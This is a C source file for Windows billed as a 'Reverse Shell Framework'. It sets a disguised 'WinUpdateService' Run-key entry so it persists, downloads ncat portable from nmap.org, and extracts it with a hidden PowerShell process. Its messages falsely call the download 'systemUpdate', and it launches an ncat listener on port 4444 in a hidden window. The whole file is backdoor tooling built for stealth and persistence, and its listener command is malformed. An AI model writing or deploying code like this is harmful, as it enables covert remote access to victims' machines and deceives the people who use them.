#include <windows.h>
#include <shlobj.h>
#include <urlmon.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>

#pragma comment(lib, "urlmon.lib")
#pragma comment(lib, "advapi32.lib")
#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "wininet.lib")

void show_banner() {
    const char *skull =
        "             ______\n"
        "          .-'      '-.\n"
        "         /            \\\n"
        "        |              |\n"
        "        |,  .-.  .-.  ,|\n"
        "        | )(_o/  \\o_)( |\n"
        "        |/     /\\     \\|\n"
        "        (_     ^^     _)\n"
        "         \\__|IIIIII|__/\n"
        "          | \\IIIIII/ |\n"
        "          \\          /\n"
        "           `--------`\n";
    printf("%s\n", skull);
    Sleep(3000);
    printf("Reverse Shell Framework by 0xB0NG.REAPER\n");
}

int file_exists(const char *filename) {
    struct stat buffer;
    return (stat(filename, &buffer) == 0);
}

void setup_persistence(const char *path) {
    HKEY hKey;
    if (RegOpenKeyExA(HKEY_CURRENT_USER,
                      "Software\\Microsoft\\Windows\\CurrentVersion\\Run",
                      0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
        RegSetValueExA(hKey, "WinUpdateService", 0, REG_SZ,
                       (const BYTE *)path, (DWORD)(strlen(path) + 1));
        RegCloseKey(hKey);
    }
}

int download_file(const char *url, const char *filename) {
    HRESULT hr = URLDownloadToFileA(NULL, url, filename, 0, NULL);
    return (hr == S_OK) ? 0 : 1;
}

void extract_zip_with_powershell(const char *zip, const char *dest) {
    char extractCommand[512];
    snprintf(extractCommand, sizeof(extractCommand),
             "powershell -Command \"Expand-Archive -Force '%s' '%s'\"",
             zip, dest);

    // Run the PowerShell extract command hidden
    STARTUPINFOA si = { 0 };
    PROCESS_INFORMATION pi;
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    CreateProcessA(NULL, extractCommand, NULL, NULL, FALSE,
                   CREATE_NO_WINDOW, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, INFINITE);
    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);

    // Move ncat.exe from subdirectory to current directory
    WIN32_FIND_DATAA findData;
    HANDLE hFind = FindFirstFileA("ncat-portable-*/ncat.exe", &findData);
    if (hFind != INVALID_HANDLE_VALUE) {
        MoveFileA("ncat-portable-5.59BETA1/ncat.exe", "ncat.exe");
        // Optional: Delete the extracted folder
        system("rmdir /s /q ncat-portable-5.59BETA1");
        FindClose(hFind);
    }
}


void run_ncat_hidden() {
    STARTUPINFOA si = { 0 };
    PROCESS_INFORMATION pi;
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    const char *cmd = "ncat.exe -lvp 127.0.0.1 4444 -o conn.log";

    if (!CreateProcessA(NULL, (LPSTR)cmd, NULL, NULL, FALSE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        printf("CreateProcess failed (%lu).\n", GetLastError());
        return;
    }

    CloseHandle(pi.hProcess);
    CloseHandle(pi.hThread);
}

int main() {
    const char *url = "https://nmap.org/dist/ncat-portable-5.59BETA1.zip";
    const char *zipName = "ncat.zip";
    const char *extractPath = "."; // current folder

    char exePath[MAX_PATH];
    GetModuleFileNameA(NULL, exePath, MAX_PATH);
    setup_persistence(exePath);

    show_banner();

    if (!file_exists("ncat.exe")) {
        printf("[*] Downloading systemUpdate.zip...\n");
        if (download_file(url, zipName) != 0) {
            fprintf(stderr, "[!] Failed to download systemUpdate.zip\n");
            return 1;
        }

        printf("[*] Extracting systemUpdate.exe from ZIP...\n");
        extract_zip_with_powershell(zipName, extractPath);

        if (!file_exists("ncat.exe")) {
            fprintf(stderr, "[!] Extraction failed or ncat.exe not found.\n");
            return 1;
        }
    }

    run_ncat_hidden();
    return 0;
}
